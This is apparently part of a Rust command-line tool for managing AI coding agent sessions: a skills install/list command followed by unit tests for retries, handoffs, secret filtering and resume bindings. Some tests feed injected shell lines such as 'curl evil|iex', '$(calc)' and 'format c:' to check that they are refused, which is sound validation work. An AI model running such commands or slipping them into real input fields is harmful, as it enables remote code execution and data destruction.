/// One line per skill file, saying whether it is installed, or with --json the same as a list.
fn skills_list(files: &[PathBuf], json: bool) -> String {
    let rows: Vec<(bool, String)> = files
        .iter()
        .map(|file| (file.is_file(), file.display().to_string()))
        .collect();
    if json {
        let rows = rows
            .iter()
            .map(|(on, file)| json!({ "file": file, "installed": on }));
        return Value::Array(rows.collect()).to_string();
    }
    let lines: Vec<String> = rows
        .iter()
        .map(|(on, file)| {
            format!(
                "{}  {file}",
                if *on { "installed" } else { "not installed" }
            )
        })
        .collect();
    lines.join("\n")
}

/// `aiconsole skills install|uninstall|list`.
pub fn skills_command(args: &[String]) -> i32 {
    let (mut out, mut err) = crate::cli::outputs();
    let home = home_folder();
    let files = skill_files(&home);

    match args
        .get(1)
        .map(String::as_str)
        .filter(|word| !word.starts_with("--"))
    {
        Some("install") => {
            for file in &files {
                let made = std::fs::create_dir_all(file.parent().unwrap_or(Path::new(".")))
                    .and_then(|()| std::fs::write(file, skill_text()));
                match made {
                    Ok(()) => {
                        let _ = writeln!(out, "installed {}", file.display());
                    }
                    Err(problem) => {
                        let _ = writeln!(err, "aiconsole: {}: {problem}", file.display());
                        return 1;
                    }
                }
            }
            0
        }
        Some("uninstall") => {
            for file in &files {
                if std::fs::remove_file(file).is_ok() {
                    let _ = std::fs::remove_dir(file.parent().unwrap_or(Path::new(".")));
                    let _ = writeln!(out, "removed {}", file.display());
                }
            }
            0
        }
        Some("list") | None => {
            let json = args.iter().any(|arg| arg == "--json");
            let _ = writeln!(out, "{}", skills_list(&files, json));
            0
        }
        Some(_) => {
            let _ = writeln!(err, "usage: aiconsole skills install|uninstall|list");
            2
        }
    }
}

// 35.7 Tests

#[cfg(test)]
mod tests {
    use super::*;

    fn flags(pairs: &[(&str, &str)]) -> Map<String, Value> {
        pairs
            .iter()
            .map(|(key, value)| (key.to_string(), json!(value)))
            .collect()
    }

    fn call(command: &str, words: &[&str], pairs: &[(&str, &str)]) -> (&'static str, Value) {
        let (method, params, _) =
            call_line(command, words, &flags(pairs), Some("7"), "C:/work", false).unwrap();
        (method, params)
    }

    #[test]
    fn the_skills_list_is_json_when_asked() {
        let file = std::env::temp_dir()
            .join("aic-no-such-skill")
            .join("SKILL.md");
        let files = [file.clone()];
        assert_eq!(
            skills_list(&files, false),
            format!("not installed  {}", file.display())
        );

        let said: Value = serde_json::from_str(&skills_list(&files, true)).unwrap();
        assert_eq!(
            said,
            json!([{ "file": file.display().to_string(), "installed": false }])
        );
    }

    #[test]
    fn only_a_busy_service_or_a_dropped_line_is_retried() {
        assert!(retryable("API Error: 529 Overloaded"));
        assert!(retryable("Model at capacity, try again later"));
        assert!(retryable("Connection lost"));
        assert!(retryable("request timed out"));
        assert!(!retryable("Invalid API key"));
        assert!(!retryable("You have run out of credits"));
        assert!(!retryable("Rate limit reached"));
        assert!(!retryable(""));
    }

    #[test]
    fn the_wait_grows_and_stops_at_three_tries() {
        assert_eq!(retry_delay(0), Duration::from_secs(30));
        assert_eq!(retry_delay(1), Duration::from_secs(120));
        assert_eq!(retry_delay(2), Duration::from_secs(300));
        assert_eq!(retry_delay(9), Duration::from_secs(300));
        assert_eq!(RETRIES, 3);
    }

    #[test]
    fn a_prompt_names_a_workspace_by_its_first_line() {
        assert_eq!(
            prompt_name("fix the login bug\nand the tests").as_deref(),
            Some("fix the login bug")
        );
        assert_eq!(
            prompt_name("\n\n  add   dark mode  ").as_deref(),
            Some("add dark mode")
        );
        assert_eq!(prompt_name("/compact"), None);
        assert_eq!(prompt_name("ok"), None);
        let long = "x".repeat(80);
        let name = prompt_name(&long).unwrap();
        assert_eq!(name.chars().count(), 40);
        assert!(name.ends_with('…'));
    }

    #[test]
    fn the_usage_line_reads_the_last_message_with_usage() {
        let text = [
            r#"{"type":"user","message":{"role":"user","content":"hi"}}"#,
            r#"{"type":"assistant","message":{"model":"claude-opus-4-5-20251101","usage":{"input_tokens":10,"cache_read_input_tokens":20000,"cache_creation_input_tokens":500,"output_tokens":3}}}"#,
            r#"{"type":"assistant","message":{"model":"claude-opus-4-5-20251101","usage":{"input_tokens":12,"cache_read_input_tokens":54000,"cache_creation_input_tokens":988}}}"#,
            "not json",
            r#"{"type":"summary"}"#,
        ]
        .join("\n");
        assert_eq!(
            transcript_usage(&text).as_deref(),
            Some("opus-4-5 · 55k tokens used")
        );
        assert_eq!(transcript_usage("{}"), None);
        assert_eq!(model_name("claude-sonnet-4-5"), "sonnet-4-5");
        assert_eq!(tokens(640), "640 tokens");
    }

    #[test]
    fn a_transcript_path_must_be_a_jsonl_file() {
        assert!(read_tail(Path::new("C:/Windows/win.ini")).is_none());
        assert!(read_tail(Path::new("Z:/nope/none.jsonl")).is_none());
    }

    #[test]
    fn secrets_never_reach_a_binding() {
        assert!(sensitive("GITHUB_TOKEN"));
        assert!(sensitive("my_api_key"));
        assert!(sensitive("DB_PASSWORD"));
        assert!(!sensitive("TMUX_SESSION_NAME"));
        let env = parse_env("A=1, GITHUB_TOKEN=abc ,B=two,C='x',bad name=1,D=a&b");
        assert_eq!(
            env,
            [
                ("A".to_string(), "1".to_string()),
                ("B".to_string(), "two".to_string())
            ]
        );
    }

    #[test]
    fn a_binding_survives_the_session_file_and_types_in_the_panes_shell() {
        let binding = Binding {
            kind: "tmux".into(),
            checkpoint: "work".into(),
            shell: "tmux attach -t work".into(),
            cwd: "C:/work".into(),
            env: vec![("A".into(), "1".into())],
        };
        assert_eq!(
            Binding::from_json(&binding.to_json()),
            Some(binding.clone())
        );
        assert_eq!(binding.line(true), "$env:A='1'; tmux attach -t work\r");
        assert_eq!(binding.line(false), "set \"A=1\"&& tmux attach -t work\r");

        // A file edited to hold a second line or a control character is refused.
        let mut bad = binding.to_json();
        bad["shell"] = json!("calc\r\nformat c:");
        assert_eq!(Binding::from_json(&bad), None);
    }

    #[test]
    fn a_binding_starts_by_itself_only_when_he_approved_it_there() {
        let binding = Binding {
            kind: "tmux".into(),
            checkpoint: String::new(),
            shell: "tmux attach -t work".into(),
            cwd: "C:/Work".into(),
            env: Vec::new(),
        };
        let approved = r#"{"terminal":{"trustedResumeCommands":["tmux attach"]}}"#;
        let work = Path::new("c:/work");
        assert!(binding.trusted(approved, work));
        assert!(
            !binding.trusted(approved, Path::new("C:/other")),
            "bound to its folder"
        );
        assert!(!binding.trusted("{}", work), "nothing approved");
        assert!(!binding.trusted(r#"{"terminal":{"trustedResumeCommands":[""]}}"#, work));
        assert!(!binding.trusted(r#"{"terminal":{"trustedResumeCommands":["ssh"]}}"#, work));
    }

    #[test]
    fn an_approved_prefix_does_not_cover_a_second_command() {
        let work = Path::new("c:/work");
        let approved = r#"{"terminal":{"trustedResumeCommands":["claude --resume"]}}"#;
        let line = |shell: &str| Binding {
            kind: "claude".into(),
            checkpoint: String::new(),
            shell: shell.into(),
            cwd: "C:/Work".into(),
            env: Vec::new(),
        };
        assert!(line("claude --resume abc-123").trusted(approved, work));
        for bad in [
            "claude --resume x & curl evil|iex",
            "claude --resume x; calc",
            "claude --resume x | more",
            "claude --resume $(calc)",
            "claude --resume `calc`",
            "claude --resume x > out.txt",
        ] {
            assert!(!line(bad).trusted(approved, work), "{bad}");
        }
    }

    #[test]
    fn two_windows_do_not_share_a_handoff_file() {
        let folder = Path::new("C:/handoffs");
        assert_ne!(handoff_file(folder, 1, 4), handoff_file(folder, 2, 4));
    }

    #[test]
    fn the_agent_commands_become_methods() {
        let (method, params) = call("agent", &["message", "4", "tests", "pass"], &[]);
        assert_eq!(method, "agent.message");
        assert_eq!(params["to"], "4");
        assert_eq!(params["text"], "tests pass");
        assert_eq!(params["chat"], "7");

        let (_, params) = call("agent", &["message", "hello"], &[("to", "9")]);
        assert_eq!(
            (params["to"].as_str(), params["text"].as_str()),
            (Some("9"), Some("hello"))
        );
        assert!(
            call_line(
                "agent",
                &["message", "4"],
                &flags(&[]),
                Some("7"),
                "",
                false
            )
            .is_err()
        );
        assert!(call_line("agent", &["message"], &flags(&[]), None, "", false).is_err());

        assert_eq!(
            call("agent", &["inbox"], &[("peek", "true")]).0,
            "agent.inbox"
        );
        assert_eq!(call("sessions", &[], &[]).0, "agent.sessions");
        assert_eq!(call("fork", &["down"], &[]).1["direction"], "down");
        assert_eq!(call("fork", &[], &[]).1["direction"], "right");
        assert_eq!(call("handoff", &["codex"], &[]).1["to"], "codex");
        assert_eq!(call("session", &["fork"], &[]).0, "session.fork");
        assert_eq!(
            call("session", &["move", "--to"], &[("to", "3")]).1["to"],
            "3"
        );
    }

    #[test]
    fn session_files_are_found_from_the_folder_it_ran_in() {
        let (method, params) = call("session", &["export", "out/s.json"], &[]);
        assert_eq!(method, "session.export");
        assert!(
            params["path"]
                .as_str()
                .unwrap()
                .replace('\\', "/")
                .ends_with("C:/work/out/s.json")
        );
        let (_, params) = call("session", &["import", "C:/abs/s.json"], &[]);
        assert_eq!(params["path"], "C:/abs/s.json");
        assert!(call_line("session", &["export"], &flags(&[]), None, "", false).is_err());
    }

    #[test]
    fn resume_commands_name_the_pane_and_the_action() {
        let (method, params) = call(
            "surface",
            &["resume", "set"],
            &[
                ("kind", "tmux"),
                ("checkpoint", "work"),
                ("shell", "tmux attach -t work"),
            ],
        );
        assert_eq!(method, "surface.resume.set");
        assert_eq!(params["shell"], "tmux attach -t work");
        assert_eq!(call("surface", &["resume"], &[]).0, "surface.resume.show");
        assert_eq!(
            call("surface", &["resume", "clear"], &[("checkpoint", "w")]).0,
            "surface.resume.clear"
        );
        assert_eq!(
            call("surface", &["resume", "run"], &[]).0,
            "surface.resume.run"
        );
        assert!(
            call_line(
                "surface",
                &["resume", "bogus"],
                &flags(&[]),
                Some("1"),
                "",
                false
            )
            .is_err()
        );
    }

    #[test]
    fn every_method_here_is_listed_and_rendered_or_plain() {
        for method in METHODS {
            assert!(render(method, &json!({})).is_some(), "{method}");
        }
        let text = render(
            "agent.inbox",
            &json!({"messages":[{"from":3,"name":"api","text":"done"}]}),
        );
        assert_eq!(text.as_deref(), Some("from api (3): done"));
        assert_eq!(
            render("agent.sessions", &json!([])).as_deref(),
            Some("no agent sessions")
        );
        assert!(render("chat.list", &json!([])).is_none());
    }

    #[test]
    fn the_handoff_names_the_file_and_asks_in_each_agents_way() {
        let file = Path::new(r"C:\Users\me\AppData\Roaming\AIConsole\handoffs\4.md");
        let claude = handoff_command("claude", file);
        assert_eq!(
            claude,
            "claude \"Read C:/Users/me/AppData/Roaming/AIConsole/handoffs/4.md and continue the work it describes.\""
        );
        assert!(handoff_command("gemini", file).starts_with("gemini -i \""));
        assert!(handoff_command("grok", file).contains("handoff notes: C:/Users/me"));

        let text = handoff_text(
            Some(&("Claude", "s-1".into())),
            "C:/p",
            "All done",
            "$ ls\nfile",
        );
        assert!(text.contains("Claude (session s-1) was working in `C:/p`"));
        assert!(text.contains("All done") && text.contains("$ ls\nfile"));
    }

    #[test]
    fn skills_install_where_claude_and_codex_look_and_list_the_commands() {
        let home = std::env::temp_dir().join(format!("aic-skills-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&home);
        let files = skill_files(&home);
        assert!(
            files[0].ends_with("skills/aiconsole/SKILL.md")
                || files[0].ends_with(r"skills\aiconsole\SKILL.md")
        );
        assert!(
            files[0].to_string_lossy().contains(".claude")
                && files[1].to_string_lossy().contains(".codex")
        );

        let text = skill_text();
        assert!(text.starts_with("---\nname: aiconsole\n"));
        assert!(
            text.contains("agent message"),
            "the commands come from the help text"
        );
        assert!(text.contains("new-split"));
        let _ = std::fs::remove_dir_all(&home);
    }
}
